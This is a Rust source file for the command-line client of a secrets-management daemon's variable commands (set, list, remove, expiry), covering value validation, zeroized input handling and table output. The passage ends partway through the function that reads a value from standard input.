//! `serafd var set`, `ls`, `rm`, `expire`, `enable`, `disable` and `note`: the client side of
//! the variable requests.
//!
//! A value is read only from the terminal (typed twice, never shown) or from
//! standard input with `--stdin`; it is never an argument. It lives in
//! zeroizing buffers, goes straight into the request, and is never printed.
//!
//! `set` and `rm` ask the daemon about the target first (a `VAR_LIST`), so a
//! stopped daemon, a sealed store, a typo in a repository name or a refused
//! change is reported before anything is typed.
//!
//! Exit codes: 0 done; 1 not found, conflict, an invalid or empty value, a
//! listing that is too large, no terminal, cancelled, or another user's
//! socket; 2 usage; 3 the two entries differ, or the peer was refused; 4 the
//! daemon is down, or the store is sealed or uninitialized (like `status`).

use std::ffi::OsStr;
use std::fs::File;
use std::io::{self, IsTerminal, Read, Write};
use std::path::Path;

use base64ct::{Base64, Encoding};
use seraf_core::{
    FileName, MAX_FILE_BYTES, MAX_VALUE_LEN, Note, StoredNote, ValueFormat, ValueRuleError,
    VariableName, check_new_value, format_utc, has_line_break,
};
use zeroize::Zeroizing;

use crate::cli::{
    DEFAULT_WITHIN_DAYS, VarExpireArgs, VarLsArgs, VarNoteArgs, VarNoteSetArgs, VarRmArgs,
    VarSetArgs, VarSwitchArgs,
};
use crate::commands::{
    EXIT_DENIED, EXIT_ERROR, EXIT_OK, Kind, exit_code_for_error, exit_code_for_response,
};
use crate::control::protocol::{MAX_NOTE_WIRE, SetSummary, decode_list};
use crate::control::{
    ClientError, NoteAction, NoteBody, Request, Response, Secret, Selector, Status, Timeouts,
    VarEntry, VarLifecycle, VarListing, call_with,
};
use crate::expiry::{self, texts};
use crate::interactive::{Attempts, MAX_ATTEMPTS, tty_exit};
use crate::tty::{TtyError, prompt_line, prompt_value};
use seraf_store::{ExpirySpec, LifecycleChange, MAX_EXPIRY_SECS, SecuredChoice};

/// A usage error: the arguments are wrong, nothing was tried.
pub const EXIT_USAGE: u8 = 2;

fn fail(message: &str) -> u8 {
    eprintln!("serafd: {message}");
    EXIT_ERROR
}

fn say(text: &str) {
    // A closed stdout must not turn into a panic or a different exit code.
    let _ = writeln!(io::stdout(), "{text}");
}

// ---------------------------------------------------------------------------
// Pure helpers (no terminal, no socket): unit-tested.
// ---------------------------------------------------------------------------

/// A value with a NUL byte, on the command line: the approved text of the store, naming the flag.
pub(crate) const NUL_ADVICE: &str =
    "A value cannot contain a NUL character. Remove it, or add --format file for binary content.";

/// A value that is not UTF-8, on the command line and in the daemon.
pub(crate) const NOT_UTF8: &str = "The value is not valid UTF-8. Remove the bytes that are not text, or add --format file for binary content.";

/// `--format text` with a line break.
pub(crate) const TEXT_LINE_BREAK: &str = "A Text value cannot contain a line break. Add --format multiline for values with line breaks. \
     echo adds a final line break: use printf '%s' for a one-line value.";

/// A Text or Multiline value over the limit whose size is not known.
pub(crate) const TOO_LONG_UNKNOWN_SIZE: &str =
    "The value must be 64 KiB or smaller. It is larger than that.";

/// Why a value is refused. The messages are fixed texts and never contain the value.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum ValueProblem {
    Empty,
    TooLong,
    Nul,
    NotUtf8,
}

impl std::fmt::Display for ValueProblem {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Empty => f.write_str(
                "the value is empty; pass --allow-empty if that is intended \
                 (with `docker exec` and --stdin, -i is needed)",
            ),
            // The real size is not known here (the input is cut one byte over the limit).
            Self::TooLong => f.write_str(TOO_LONG_UNKNOWN_SIZE),
            Self::Nul => f.write_str(NUL_ADVICE),
            Self::NotUtf8 => f.write_str(NOT_UTF8),
        }
    }
}

/// Checks a value the way the daemon will (size, no NUL, UTF-8), plus the empty value.
///
/// The bytes are checked in place, so no second copy of the value is made.
pub(crate) fn check_value(bytes: &[u8], allow_empty: bool) -> Result<(), ValueProblem> {
    if bytes.len() > MAX_VALUE_LEN {
        return Err(ValueProblem::TooLong);
    }
    if bytes.contains(&0) {
        return Err(ValueProblem::Nul);
    }
    if std::str::from_utf8(bytes).is_err() {
        return Err(ValueProblem::NotUtf8);
    }
    if bytes.is_empty() && !allow_empty {
        return Err(ValueProblem::Empty);
    }
    Ok(())
}

/// Why two typed entries are not accepted as the value.
pub(crate) fn check_value_pair(
    first: &[u8],
    second: &[u8],
    allow_empty: bool,
) -> Result<(), String> {
    if first != second {
        return Err("the two entries do not match: type the same value twice".into());
    }
    check_value(first, allow_empty).map_err(|p| p.to_string())
}

/// A hint for a `--stdin` value whose only newline is the last byte, which
/// `echo` and most editors add and which is stored as part of the value.
pub(crate) fn trailing_newline_note(bytes: &[u8]) -> Option<&'static str> {
    // One newline splits the bytes into exactly two pieces.
    let one_newline = bytes.split(|b| *b == b'\n').count() == 2;
    // Only a Windows line ending needs its carriage return removed too: elsewhere a carriage
    // return may be meant, and the advice must not delete it.
    if one_newline && bytes.ends_with(b"\r\n") {
        Some(
            "note: the value ends with a newline, which is stored as part of it; \
             strip it, e.g. `tr -d '\\r\\n' < file | serafd var set ... --stdin NAME`",
        )
    } else if one_newline && bytes.ends_with(b"\n") {
        Some(
            "note: the value ends with a newline, which is stored as part of it; \
             strip it, e.g. `tr -d '\\n' < file | serafd var set ... --stdin NAME`",
        )
    } else {
        None
    }
}

/// The note for a value with a carriage return that is not part of a CRLF. It suggests no
/// command: removing it could join two lines, or delete one that was meant.
pub(crate) const LONE_CR_NOTE: &str = "note: the value contains a carriage return that is not part of a Windows line ending. It was kept. If you did not intend it, check how the value was made.";

/// Whether `bytes` have a carriage return that is not followed by a line feed.
pub(crate) fn has_lone_cr(bytes: &[u8]) -> bool {
    bytes
        .iter()
        .enumerate()
        .any(|(i, b)| *b == b'\r' && bytes.get(i + 1) != Some(&b'\n'))
}

/// The target in words, as the daemon words it.
pub(crate) fn describe(selector: &Selector) -> String {
    match selector {
        Selector::All => "all variables".into(),
        Selector::Global => "global".into(),
        Selector::Repository(r) => format!("repository {r}"),
        Selector::Environment(r, e) => format!("environment {r}/{e}"),
    }
}

/// What `set` is about to do, in one line.
pub(crate) fn plan_line(
    name: &VariableName,
    target: &str,
    existing: Option<(u32, bool)>,
    choice: SecuredChoice,
) -> String {
    match existing {
        None => {
            let flag = if choice == SecuredChoice::Plain {
                "plain"
            } else {
                "secured"
            };
            format!("Setting {name} in {target}: new, {flag}")
        }
        Some((version, false)) if choice == SecuredChoice::Secured => format!(
            "Setting {name} in {target}: replacing version {version}; it becomes secured \
             for good ({version} {} re-encrypted)",
            if version == 1 { "version" } else { "versions" }
        ),
        Some((version, secured)) => format!(
            "Setting {name} in {target}: replacing version {version}, {}",
            if secured { "secured" } else { "plain" }
        ),
    }
}

fn scope_word(e: &VarEntry) -> &'static str {
    match (&e.repository, &e.environment) {
        (None, _) => "global",
        (Some(_), None) => "repository",
        (Some(_), Some(_)) => "environment",
    }
}

/// What a variable's lifecycle makes of it at a time, for the STATE column and the filters.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum LifeState {
    /// The access data failed its check, so the lifecycle is not known.
    Unverified,
    /// Switched on and with no expiry.
    Enabled,
    /// Switched on, and expiring in this many days (rounded up) at this time.
    Expiring { days: i64, at: i64 },
    /// Past its expiry and switched on.
    Expired,
    /// Switched off; `expired` if its expiry has passed as well.
    Disabled { expired: bool },
}

/// The days from `now` to `at`, rounded up, so "expires in 1 day" is the last 24 hours.
fn days_until(at: i64, now: i64) -> i64 {
    (at - now + 86_399).div_euclid(86_400)
}

/// The state of a lifecycle at `now`, the daemon's time.
pub(crate) fn life_state(lifecycle: Option<VarLifecycle>, now: i64) -> LifeState {
    let Some(lc) = lifecycle else {
        return LifeState::Unverified;
    };
    let expired = lc.expires_at.is_some_and(|at| at <= now);
    match (lc.enabled, lc.expires_at) {
        (false, _) => LifeState::Disabled { expired },
        (true, Some(_)) if expired => LifeState::Expired,
        (true, Some(at)) => LifeState::Expiring {
            days: days_until(at, now),
            at,
        },
        (true, None) => LifeState::Enabled,
    }
}

impl LifeState {
    /// The STATE column.
    fn text(self) -> String {
        match self {
            Self::Unverified => "(unverified)".into(),
            Self::Enabled => "enabled".into(),
            Self::Expiring { days: 1, .. } => "expires in 1 day".into(),
            Self::Expiring { days, .. } => format!("expires in {days} days"),
            Self::Expired => "expired".into(),
            Self::Disabled { expired: false } => "disabled".into(),
            Self::Disabled { expired: true } => "disabled, expired".into(),
        }
    }
}

/// Which variables `var ls` shows.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum LsFilter {
    All,
    /// Enabled, not expired, expiring within this many days.
    Expiring(u32),
    /// Switched off.
    Disabled,
    /// Past the expiry, whether switched on or off.
    Expired,
}

impl LsFilter {
    pub(crate) fn from_args(args: &VarLsArgs) -> Self {
        if args.expiring {
            Self::Expiring(args.within.unwrap_or(DEFAULT_WITHIN_DAYS))
        } else if args.disabled {
            Self::Disabled
        } else if args.expired {
            Self::Expired
        } else {
            Self::All
        }
    }

    /// Whether a variable with this lifecycle is shown at `now`. A lifecycle that is not
    /// known matches no filter; the caller refuses to filter when any is unknown.
    pub(crate) fn matches(self, lifecycle: Option<VarLifecycle>, now: i64) -> bool {
        let state = life_state(lifecycle, now);
        match self {
            Self::All => true,
            Self::Expiring(within) => matches!(
                state,
                LifeState::Expiring { at, .. } if at - now <= i64::from(within) * 86_400
            ),
            Self::Disabled => matches!(state, LifeState::Disabled { .. }),
            Self::Expired => matches!(
                state,
                LifeState::Expired | LifeState::Disabled { expired: true }
            ),
        }
    }

    /// What an empty result is called.
    fn nothing(self) -> String {
        match self {
            Self::All => "no variables: add one with `serafd var set`".into(),
            Self::Expiring(days) => format!(
                "no variables expire within {days} days: see all of them with `serafd var ls`"
            ),
            Self::Disabled => {
                "no variables are disabled: see all of them with `serafd var ls`".into()
            }
            Self::Expired => {
                "no variables have expired: see all of them with `serafd var ls`".into()
            }
        }
    }
}

/// A file name as a terminal shows it: backslashes and control characters escaped, so a name
/// cannot move the cursor, start a line of its own or pass for another column.
pub(crate) fn escape_name(name: &str) -> String {
    use std::fmt::Write as _;
    let mut out = String::with_capacity(name.len());
    for c in name.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            c if c.is_control() => {
                let _ = write!(out, "\\u{{{:x}}}", u32::from(c));
            }
            c => out.push(c),
        }
    }
    out
}

/// A file's size in KiB with one decimal, rounded up. The stored size is read from the blob
/// without opening it and can be up to 2 bytes above the file's, so it is not shown in bytes.
pub(crate) fn file_size_text(bytes: u64) -> String {
    let tenths = (u128::from(bytes) * 10).div_ceil(1024);
    format!("{}.{} KiB", tenths / 10, tenths % 10)
}

/// The listing as a table: SCOPE, REPOSITORY, ENVIRONMENT, NAME, FORMAT, SECURED, VERSION,
/// UPDATED (UTC), STATE, EXPIRES (UTC), and for a File its SIZE and FILE NAME (escaped). Never
/// the size of a Text or Multiline value. `now` is the daemon's time.
pub(crate) fn render_table(entries: &[VarEntry], now: i64) -> String {
    const COLUMNS: usize = 12;
    let mut rows: Vec<[String; COLUMNS]> = vec![[
        "SCOPE".into(),
        "REPOSITORY".into(),
        "ENVIRONMENT".into(),
        "NAME".into(),
        "FORMAT".into(),
        "SECURED".into(),
        "VERSION".into(),
        "UPDATED (UTC)".into(),
        "STATE".into(),
        "EXPIRES (UTC)".into(),
        "SIZE".into(),
        "FILE NAME".into(),
    ]];
    for e in entries {
        rows.push([
            scope_word(e).into(),
            e.repository
                .as_ref()
                .map_or_else(|| "-".into(), ToString::to_string),
            e.environment
                .as_ref()
                .map_or_else(|| "-".into(), ToString::to_string),
            e.name.to_string(),
            e.format.to_string(),
            if e.secured { "yes" } else { "no" }.into(),
            e.version.to_string(),
            format_utc(e.updated_at),
            life_state(e.lifecycle, now).text(),
            e.lifecycle
                .and_then(|lc| lc.expires_at)
                .map_or_else(|| "-".into(), format_utc),
            e.file_size.map_or_else(|| "-".into(), file_size_text),
            e.file_name
                .as_ref()
                .map_or_else(|| "-".into(), |n| escape_name(n.as_str())),
        ]);
    }
    let mut widths = [0_usize; COLUMNS];
    for row in &rows {
        for (w, cell) in widths.iter_mut().zip(row) {
            *w = (*w).max(cell.chars().count());
        }
    }
    let mut out = String::new();
    for row in &rows {
        let line: Vec<String> = row
            .iter()
            .zip(widths)
            .map(|(cell, w)| format!("{cell:<w$}"))
            .collect();
        out.push_str(line.join("  ").trim_end());
        out.push('\n');
    }
    out
}

/// Whether an answer to a yes/no question is a yes. Anything else is a no.
pub(crate) fn is_yes(answer: &str) -> bool {
    matches!(answer.trim().to_ascii_lowercase().as_str(), "y" | "yes")
}

/// Does `entry` live exactly at `target`?
fn lives_at(entry: &VarEntry, target: &Selector) -> bool {
    match target {
        Selector::All => false,
        Selector::Global => entry.repository.is_none(),
        Selector::Repository(r) => {
            entry.repository.as_ref() == Some(r) && entry.environment.is_none()
        }
        Selector::Environment(r, e) => {
            entry.repository.as_ref() == Some(r) && entry.environment.as_ref() == Some(e)
        }
    }
}

/// Reads at most `max` bytes into a zeroizing buffer sized up front.
///
/// One byte more than the maximum is read, so a value that is too long is seen
/// as such instead of being cut off, and nothing past that is read. The buffer never grows,
/// so no stale copy is left behind by a reallocation.
pub(crate) fn read_limited(r: impl Read, max: usize) -> Result<Secret, ValueReadError> {
    let mut buf = Zeroizing::new(Vec::with_capacity(max + 1));
    r.take(max as u64 + 1)
        .read_to_end(&mut buf)
        .map_err(ValueReadError::Io)?;
    if buf.len() > max {
        return Err(ValueReadError::TooLong);
    }
    Ok(buf)
}

/// Reads at most [`MAX_VALUE_LEN`] bytes: [`read_limited`] with the limit of a text value.
pub(crate) fn read_value_limited(r: impl Read) -> Result<Secret, ValueReadError> {
    read_limited(r, MAX_VALUE_LEN)
}

/// Why standard input could not be read as a value.
#[derive(Debug)]
pub(crate) enum ValueReadError {
    TooLong,
    Io(io::Error),
}

/// The refusal of a value over the limit of its format, with the approved text.
///
/// `len` is the size only if it is really known; a pipe is read one byte past the limit and no
/// further, so its size is not, and the text says only that the input is larger.
pub(crate) fn too_large_text(
    format: Option<ValueFormat>,
    len: Option<usize>,
    file_name: Option<&FileName>,
) -> String {
    let name = file_name.map(|n| n.as_str().to_owned());
    match (format == Some(ValueFormat::File), len) {
        (true, Some(len)) => ValueRuleError::FileTooLarge { len, name }.to_string(),
        (true, None) => format!(
            "The file must be 48 KiB or smaller, which is 64 KiB as base64. {} is larger than that.",
            name.as_deref().unwrap_or("The file")
        ),
        (false, Some(len)) => ValueRuleError::TooLong { len }.to_string(),
        (false, None) => TOO_LONG_UNKNOWN_SIZE.to_owned(),
    }
}

/// A value read from standard input, checked and ready to send. `Debug` shows no content.
pub(crate) struct Prepared {
    /// The format it is stored in.
    pub(crate) format: ValueFormat,
    /// The value as sent: the text, or for a File its base64.
    pub(crate) value: Secret,
    /// A note for standard error once the value is stored, for a value whose only line break is
    /// the last byte.
    pub(crate) note: Option<&'static str>,
    /// A note for standard error once the value is stored, for a value with a carriage return
    /// that is not part of a CRLF.
    pub(crate) cr_note: Option<&'static str>,
}

impl std::fmt::Debug for Prepared {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Prepared")
            .field("format", &self.format)
            .field("value", &"[REDACTED]")
            .field("note", &self.note)
            .field("cr_note", &self.cr_note)
            .finish()
    }
}

/// Checks what was read from standard input against the format asked for, picks the format if
/// none was asked for, and builds what is sent. Runs the rules of `seraf_core` on the raw input
/// before anything is built from it, so the approved texts show.
///
/// - **No format:** input with a line break is Multiline, other input Text.
/// - **Text:** a line break is refused (the last one too: `echo` adds it).
/// - **Multiline:** UTF-8 without NUL.
/// - **File:** any bytes, 1 to [`MAX_FILE_BYTES`]; they are encoded as base64 in a zeroizing
///   buffer of its exact size, so nothing reallocates and leaves a copy.
///
/// The messages never contain the value.
pub(crate) fn prepare_input(
    bytes: Secret,
    format: Option<ValueFormat>,
    file_name: Option<&FileName>,
    allow_empty: bool,
) -> Result<Prepared, String> {
    if format == Some(ValueFormat::File) {
        return prepare_file(&bytes, file_name);
    }
    if bytes.len() > MAX_VALUE_LEN {
        return Err(too_large_text(format, Some(bytes.len()), None));
    }
    if bytes.contains(&0) {
        return Err(NUL_ADVICE.to_owned());
    }
    let text = std::str::from_utf8(&bytes).map_err(|_| NOT_UTF8.to_owned())?;
    if bytes.is_empty() && !allow_empty {
        return Err(ValueProblem::Empty.to_string());
    }
    let line_break = has_line_break(text);
    let chosen = match format {
        Some(ValueFormat::Text) if line_break => return Err(TEXT_LINE_BREAK.to_owned()),
        Some(chosen) => chosen,
        None if line_break => ValueFormat::Multiline,
        None => ValueFormat::Text,
    };
    // The same rules as the daemon's, so a refusal comes before anything is sent.
    check_new_value(chosen, text, None).map_err(|e| e.to_string())?;
    // A one-line value that ends with a line break was not asked to be Multiline: say so.
    let note = if format.is_none() {
        trailing_newline_note(&bytes)
    } else {
        None
    };
    // Only for a format that was not asked for: with --format the choice was made.
    let cr_note = (format.is_none() && has_lone_cr(&bytes)).then_some(LONE_CR_NOTE);
    Ok(Prepared {
        format: chosen,
        value: bytes,
        note,
        cr_note,
    })
}

fn prepare_file(bytes: &[u8], file_name: Option<&FileName>) -> Result<Prepared, String> {
    if bytes.is_empty() {
        return Err(ValueRuleError::FileEmpty.to_string());
    }
    if bytes.len() > MAX_FILE_BYTES {
        return Err(too_large_text(
            Some(ValueFormat::File),
            Some(bytes.len()),
            file_name,
        ));
    }
    // Sized up front: the buffer never grows, so no unwiped copy is left behind.
    let mut encoded = Zeroizing::new(vec![0_u8; bytes.len().div_ceil(3) * 4]);
    let written = Base64::encode(bytes, &mut encoded)
        .map_err(|_| ValueRuleError::FileNotBase64.to_string())?
        .len();
    debug_assert_eq!(written, encoded.len());
    let text =
        std::str::from_utf8(&encoded).map_err(|_| ValueRuleError::FileNotBase64.to_string())?;
    check_new_value(ValueFormat::File, text, file_name).map_err(|e| e.to_string())?;
    Ok(Prepared {
        format: ValueFormat::File,
        value: encoded,
        note: None,
        cr_note: None,
    })
}

// ---------------------------------------------------------------------------
// The commands.
// ---------------------------------------------------------------------------

/// Parses the name argument. The message never repeats the argument: it may be a secret typed in the wrong place.
fn parse_name(raw: &OsStr) -> Result<VariableName, u8> {
    raw.to_str()
        .and_then(|s| VariableName::new(s).ok())
        .ok_or_else(|| {
            eprintln!(
                "serafd: the variable name is not valid; use ASCII letters, digits and '_', \
                 not starting with a digit, at most 128 bytes; check the name and try again"
            );
            EXIT_USAGE
        })
}

/// What the daemon said about a target.
enum Listing {
    /// The target exists; these are its variables and the daemon's time.
    Found(VarListing),
    /// A repository or environment does not exist (the daemon's words).
    Missing(String),
}

/// Prints a refusal of the daemon and returns the exit code for it.
fn refused(kind: Kind, resp: &Response) -> u8 {
    // The daemon's message already says what to do next.
    eprintln!("serafd: {}", resp.message);
    exit_code_for_response(kind, resp)
}

/// Asks the daemon for the variables of `selector`.
fn list(socket: &Path, kind: Kind, selector: &Selector) -> Result<Listing, u8> {
    match call_with(
        socket,
        &Request::VarList(selector.clone()),
        Timeouts::INTERACTIVE,
    ) {
        Ok(resp) if resp.status == Status::Ok => match decode_list(&resp.body) {
            Ok(listing) => Ok(Listing::Found(listing)),
            Err(e) => {
                eprintln!("serafd: {}", ClientError::Protocol(e));
                Err(EXIT_ERROR)
            }
        },
        Ok(resp) if resp.status == Status::NotFound => Ok(Listing::Missing(resp.message)),
        Ok(resp) => Err(refused(kind, &resp)),
        Err(e) => {
            eprintln!("serafd: {e}");
            Err(exit_code_for_error(kind, &e))
        }
    }
}

/// Reports the answer to a change and returns the exit code.
fn conclude(kind: Kind, result: Result<Response, ClientError>) -> u8 {
    match result {
        Ok(resp) if resp.status == Status::Ok => {
            say(&resp.message);
            EXIT_OK
        }
        Ok(resp) => refused(kind, &resp),
        Err(e) => {
            eprintln!("serafd: {e}");
            exit_code_for_error(kind, &e)
        }
    }
}

/// `serafd var set`.
#[must_use]
pub fn run_set(args: &VarSetArgs) -> u8 {
    set(args).unwrap_or_else(|code| code)
}

fn set(args: &VarSetArgs) -> Result<u8, u8> {
    if !args.extra.is_empty() {
        eprintln!(
            "serafd: values are never taken from the command line; nothing was set. \
             If that was a real secret, it is now in your shell history and the process \
             list: rotate it. Run `serafd var set` without the value and type it when asked, \
             or pass --stdin."
        );
        return Err(EXIT_USAGE);
    }
    let name = parse_name(&args.name)?;
    let target = args.scope.selector();
    let lifecycle = lifecycle_change(args)?;
    let file_name = check_format_args(args)?;
    let choice = if args.secured {
        SecuredChoice::Secured
    } else if args.plain {
        SecuredChoice::Plain
    } else {
        SecuredChoice::Keep
    };
    if args.stdin && io::stdin().is_terminal() {
        return Err(fail(
            "--stdin needs the value on standard input (a pipe or a file), not a terminal; \
             without --stdin the value is asked for here",
        ));
    }
    let socket = args.socket.as_path();
    let words = describe(&target);
    let mut notes: Vec<String> = Vec::new();
    // The format and file name of the version this one replaces, to say what the change loses.
    let mut previous: Option<Previous> = None;
    let existing = match list(socket, Kind::VarSet, &target)? {
        Listing::Found(listing) => {
            let found = listing
                .entries
                .iter()
                .find(|e| lives_at(e, &target) && e.name == name);
            // A past date is refused now, before the value is typed; the daemon checks it again.
            let stored = found.and_then(|e| e.lifecycle).and_then(|lc| lc.expires_at);
            precheck_expiry(lifecycle.expiry, stored, listing.now, "--expires never")
                .map_err(|why| fail(&why))?;
            previous = found.map(|e| Previous {
                format: e.format,
                file_name: e.file_name.clone(),
            });
            found.map(|e| (e.version, e.secured))
        }
        Listing::Missing(why) => {
            if !args.create {
                // The daemon's words already say what to do next.
                eprintln!("serafd: {why}");
                return Err(EXIT_ERROR);
            }
            notes.extend(missing_parts(socket, &target)?);
            None
        }
    };
    if existing.is_some_and(|(_, secured)| secured) && choice == SecuredChoice::Plain {
        return Err(fail(&format!(
            "{name} is secured and cannot be made plain; \
             delete it with `serafd var rm` and set it again"
        )));
    }
    for note in &notes {
        eprintln!("{note}");
    }
    eprintln!("{}", plan_line(&name, &words, existing, choice));

    // What was noticed in the input. It is said once the value is stored, when it is true.
    let mut input_notes: Vec<String> = Vec::new();
    let (format, value) = if args.stdin {
        let prepared = stdin_value(args.format, file_name.as_ref(), args.allow_empty)?;
        input_notes.extend(prepared.note.map(|note| format!("serafd: {note}")));
        input_notes.extend(prepared.cr_note.map(str::to_owned));
        (prepared.format, prepared.value)
    } else {
        // The terminal takes one line, so it is Text (a format other than Text was refused).
        (ValueFormat::Text, enter_value(&name, args.allow_empty)?)
    };
    let context = SetContext {
        input_notes,
        previous,
        explicit_format: args.format.is_some(),
        has_file_name: file_name.is_some(),
    };
    let request = Request::VarSet {
        target,
        name,
        secured: choice,
        create: args.create,
        lifecycle,
        format,
        file_name: file_name.map(|n| n.as_str().to_owned()),
        value,
    };
    Ok(conclude_set(
        call_with(socket, &request, Timeouts::INTERACTIVE),
        &context,
    ))
}

/// Checks `--format` and `--file-name` before the daemon is asked or anything is typed, and
/// returns the validated file name. A usage error (exit 2) says what to do instead.
fn check_format_args(args: &VarSetArgs) -> Result<Option<FileName>, u8> {
    if args.file_name.is_some() && args.format != Some(ValueFormat::File) {
        return Err(usage(&ValueRuleError::FileNameWithoutFile.to_string()));
    }
    let file_name = args
        .file_name
        .as_deref()
        .map(FileName::new)
        .transpose()
        .map_err(|e| usage(&e.to_string()))?;
    if let Some(format @ (ValueFormat::Multiline | ValueFormat::File)) = args.format
        && !args.stdin
    {
        return Err(usage(&format!(
            "--format {format} needs --stdin, because the terminal prompt takes one line of text. \
             Add --stdin and give the value on standard input, \
             for example `serafd var set ... --format {format} --stdin < FILE`."
        )));
    }
    Ok(file_name)
}

/// The format and file name of the version that a `set` replaces.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct Previous {
    pub(crate) format: ValueFormat,
    pub(crate) file_name: Option<FileName>,
}

/// What `set` knew before it asked, to compare with the answer.
#[derive(Clone, Debug)]
pub(crate) struct SetContext {
    /// Notes about the input, to print once it is stored. They never contain content.
    pub(crate) input_notes: Vec<String>,
    /// The replaced version; `None` for a new variable. It was read before the value was
    /// entered, so a change by someone else in between can make a note about it inexact.
    pub(crate) previous: Option<Previous>,
    /// Whether `--format` was given.
    pub(crate) explicit_format: bool,
    /// Whether `--file-name` was given.
    pub(crate) has_file_name: bool,
}

/// The note when normalization changed a Multiline value.
pub(crate) const CRLF_NOTE: &str = "note: Windows line endings were changed to LF. To keep the bytes exactly, use --format file (at most 48 KiB).";
/// The note when a leading byte order mark was removed.
pub(crate) const BOM_NOTE: &str = "note: a byte order mark at the start was removed. To keep the bytes exactly, use --format file (at most 48 KiB).";

/// A word for a POSIX shell: as it is if it has only ASCII letters, digits, `.`, `_` and `-`,
/// otherwise in single quotes with each `'` written as `'\''`.
fn shell_word(s: &str) -> String {
    let plain = !s.is_empty()
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'));
    if plain { s.to_owned() } else { quoted(s) }
}

/// `s` in single quotes for a POSIX shell. Also used where a name is mentioned in a sentence,
/// so that a name made of words cannot pose as part of the message.
fn quoted(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// `--file-name NAME` for a shell. A name that starts with `-` is joined with `=`, because
/// otherwise it would be read as another option.
pub(crate) fn file_name_flag(name: &str) -> String {
    if name.starts_with('-') {
        format!("--file-name={}", shell_word(name))
    } else {
        format!("--file-name {}", shell_word(name))
    }
}

/// The notes for standard error after a `set` went through, in order: what was noticed in the
/// input, what normalization changed, then what replacing the old version lost. Fixed texts; they never contain content.
pub(crate) fn set_notes(summary: &SetSummary, context: &SetContext) -> Vec<String> {
    let mut notes = context.input_notes.clone();
    if summary.normalized.crlf {
        notes.push(CRLF_NOTE.to_owned());
    }
    if summary.normalized.bom {
        notes.push(BOM_NOTE.to_owned());
    }
    if let Some(previous) = &context.previous {
        // A format that was asked for is not a surprise.
        if previous.format != summary.format && !context.explicit_format {
            // The old file name goes with it, or following the advice would lose the name.
            let name = previous
                .file_name
                .as_ref()
                .map(|n| format!(" {}", file_name_flag(n.as_str())))
                .unwrap_or_default();
            // No full stop after the options: it would be copied along with them.
            notes.push(if previous.format == ValueFormat::Text {
                // Without --format only a line break leaves Text, and --format text refuses it.
                format!(
                    "note: the format changed from text to {}, because the value has a line break. To keep text, set the value again without the line break.",
                    summary.format
                )
            } else {
                format!(
                    "note: the format changed from {old} to {new}. To keep it, set the value again with: --stdin --format {old}{name}",
                    old = previous.format,
                    new = summary.format
                )
            });
        }
        if let Some(old) = &previous.file_name
            && summary.format == ValueFormat::File
            && !context.has_file_name
        {
            notes.push(format!(
                "note: the file name {} was removed. To keep it, set the value again with: --stdin --format file {}",
                quoted(&escape_name(old.as_str())),
                file_name_flag(old.as_str())
            ));
        }
    }
    notes
}

/// Reports the answer to a `set`: the daemon's message on standard output, then each warning on
/// standard error after `warning: ` and each note (ADR 0026; the exit code stays 0).
fn conclude_set(result: Result<Response, ClientError>, context: &SetContext) -> u8 {
    match result {
        Ok(resp) if resp.status == Status::Ok => {
            say(&resp.message);
            match SetSummary::decode(&resp.body) {
                Ok(summary) => {
                    for warning in &summary.warnings {
                        eprintln!("warning: {}", warning.text());
                    }
                    for note in set_notes(&summary, context) {
                        eprintln!("{note}");
                    }
                    EXIT_OK
                }
                Err(e) => {
                    eprintln!("serafd: {}", ClientError::Protocol(e));
                    EXIT_ERROR
                }
            }
        }
        other => conclude(Kind::VarSet, other),
    }
}

/// The lifecycle that the flags of `var set` ask for.
fn lifecycle_change(args: &VarSetArgs) -> Result<LifecycleChange, u8> {
    let reminders = expiry::reminders_from_args(&args.remind).map_err(|why| usage(&why))?;
    Ok(LifecycleChange {
        enabled: args.disabled.then_some(false),
        expiry: args
            .expires
            .map_or(ExpirySpec::Keep, expiry::ExpiryArg::spec),
        reminders,
    })
}

/// Reports a usage error (a fixed text, never an argument) and returns the exit code.
fn usage(message: &str) -> u8 {
    eprintln!("serafd: {message}");
    EXIT_USAGE
}

/// Refuses a new expiry that is not in the future, or too far ahead, by the daemon's time
/// `now`. An expiry that is already stored is kept as it is, even if it has passed. The
/// daemon makes the same check; this one runs before anything is typed.
pub(crate) fn precheck_expiry(
    spec: ExpirySpec,
    stored: Option<i64>,
    now: i64,
    never: &str,
) -> Result<(), String> {
    let ExpirySpec::At(at) = spec else {
        return Ok(());
    };
    if stored == Some(at) {
        return Ok(());
    }
    if at <= now {
        return Err(texts::expiry_in_past(at, now, never));
    }
    if at > now.saturating_add(MAX_EXPIRY_SECS) {
        return Err(texts::expiry_too_far(never));
    }
    Ok(())
}

/// For `--create`: which of the repository and the environment will be created.
fn missing_parts(socket: &Path, target: &Selector) -> Result<Vec<String>, u8> {
    match target {
        Selector::Repository(r) => Ok(vec![format!("repository {r} will be created")]),
        Selector::Environment(r, e) => {
            let repo = Selector::Repository(r.clone());
            let mut notes = Vec::new();
            if matches!(list(socket, Kind::VarSet, &repo)?, Listing::Missing(_)) {
                notes.push(format!("repository {r} will be created"));
            }
            notes.push(format!("environment {r}/{e} will be created"));
            Ok(notes)
        }
        Selector::All | Selector::Global => Ok(Vec::new()),
    }
}

/// Reads the value from standard input (a pipe or a file) and checks it.
///
/// At most 65,536 bytes are read for text and 49,152 for a file, plus one byte to see that the
/// input is larger. The size of the file is not used: standard input may start anywhere in it,
/// and what is left to read is what counts.
fn stdin_value(
    format: Option<ValueFormat>,
    file_name: Option<&FileName>,
    allow_empty: bool,
) -> Result<Prepared, u8> {
    let max = if format == Some(ValueFormat::File) {
        MAX_FILE_BYTES
    } else {
        MAX_VALUE_LEN
    };
    // A duplicate of fd 0 read directly: the standard library's stdin keeps an
    // internal buffer that is not zeroized.
    let fd = nix::unistd::dup(io::stdin()).map_err(|e| {
        fail(&format!(
            "cannot read stdin: {e}: check the pipe or file and try again"
        ))
    })?;
